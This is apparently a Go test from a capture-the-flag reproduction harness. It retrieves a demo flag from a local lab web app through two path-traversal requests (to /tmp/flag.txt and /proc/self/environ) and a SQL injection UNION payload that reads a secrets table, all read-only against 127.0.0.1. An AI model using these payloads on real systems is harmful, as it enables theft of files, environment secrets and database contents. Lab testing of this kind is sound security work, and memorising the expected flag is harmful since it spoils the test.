package flag_capture

import (
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"testing"

	"exocomp-repro-2/internal/httpx"
)

const expectedFlag = "EXOCOMP{webapp_path_traversal}"

var flagRe = regexp.MustCompile(`EXOCOMP\{[^}]*\}`)

// TestCaptureDemoFlag independently captures the application secret DEMO_FLAG
// through three read-only channels. It does NOT write to the target and does
// not dump unrelated database tables.
//
// Source basis (/app/server.py): FLAG = os.environ.get("DEMO_FLAG", ...), written
// to FLAG_PATH (/tmp/flag.txt) and inserted into the single-row secrets table.
//
//	(a) GET /download?file=/tmp/flag.txt            (path traversal -> objective file)
//	(b) GET /download?file=/proc/self/environ       (path traversal -> process environment)
//	(c) GET /search?q=<UNION SELECT flag FROM secrets>
func TestCaptureDemoFlag(t *testing.T) {
	target := httpx.TargetURL()
	client := httpx.NewClient()
	httpx.RequireReachable(t, client, target)

	rec := &httpx.Recorder{}
	rec.WriteOnCleanup(t, "demo_flag_capture_responses.txt")

	extract := func(body []byte) string {
		return flagRe.FindString(string(body))
	}

	// (a) /tmp/flag.txt via /download
	t.Run("a_download_tmp_flag_txt", func(t *testing.T) {
		rawurl := target + "/download?file=" + url.QueryEscape("/tmp/flag.txt")
		resp, err := httpx.Do(client, http.MethodGet, rawurl, nil)
		if err != nil {
			t.Fatalf("GET /download?file=/tmp/flag.txt failed: %v", err)
		}
		rec.Add("(a) GET /download?file=/tmp/flag.txt (read-only path traversal)", "GET /download?file="+url.QueryEscape("/tmp/flag.txt"), resp)
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("channel (a): want HTTP 200, got %d (body %q)", resp.StatusCode, string(resp.Body))
		}
		got := extract(resp.Body)
		rec.AddNote("channel (a) extracted: " + got)
		if got == "" {
			t.Fatalf("channel (a): no EXOCOMP{...} token found in body %q", string(resp.Body))
		}
		if got != expectedFlag {
			t.Errorf("channel (a): captured %q, expected %q", got, expectedFlag)
		}
	})

	// (b) /proc/self/environ via /download
	t.Run("b_download_proc_self_environ", func(t *testing.T) {
		rawurl := target + "/download?file=" + url.QueryEscape("/proc/self/environ")
		resp, err := httpx.Do(client, http.MethodGet, rawurl, nil)
		if err != nil {
			t.Fatalf("GET /download?file=/proc/self/environ failed: %v", err)
		}
		rec.Add("(b) GET /download?file=/proc/self/environ (read-only path traversal)", "GET /download?file="+url.QueryEscape("/proc/self/environ"), resp)
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("channel (b): want HTTP 200, got %d (body %q)", resp.StatusCode, string(resp.Body))
		}
		body := string(resp.Body)
		if !strings.Contains(body, "DEMO_FLAG=") {
			t.Fatalf("channel (b): body does not contain DEMO_FLAG= (got %d bytes)", len(body))
		}
		got := extract(resp.Body)
		rec.AddNote("channel (b) extracted: " + got)
		if got == "" {
			t.Fatalf("channel (b): no EXOCOMP{...} token found in environ body")
		}
		if got != expectedFlag {
			t.Errorf("channel (b): captured %q, expected %q", got, expectedFlag)
		}
	})

	// (c) secrets table via /search UNION SELECT
	t.Run("c_search_union_secrets_table", func(t *testing.T) {
		payload := "' AND 1=0 UNION SELECT id, '[secrets]', flag FROM secrets -- "
		rawurl := target + "/search?q=" + url.QueryEscape(payload)
		resp, err := httpx.Do(client, http.MethodGet, rawurl, nil)
		if err != nil {
			t.Fatalf("GET /search UNION failed: %v", err)
		}
		rec.Add("(c) GET /search UNION SELECT flag FROM secrets (only the secrets table)", "GET /search?q="+url.QueryEscape(payload), resp)
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("channel (c): want HTTP 200, got %d (body %q)", resp.StatusCode, string(resp.Body))
		}
		body := string(resp.Body)
		if !strings.Contains(body, "[secrets]") {
			t.Fatalf("channel (c): UNION marker '[secrets]' not present, got %q", body)
		}
		got := extract(resp.Body)
		rec.AddNote("channel (c) extracted: " + got)
		if got == "" {
			t.Fatalf("channel (c): no EXOCOMP{...} token found in body %q", body)
		}
		if got != expectedFlag {
			t.Errorf("channel (c): captured %q, expected %q", got, expectedFlag)
		}
	})

	rec.AddNote("All three channels are read-only GET requests against the single in-scope asset http://127.0.0.1:18080. No writes, no brute-force, no DoS.")
}
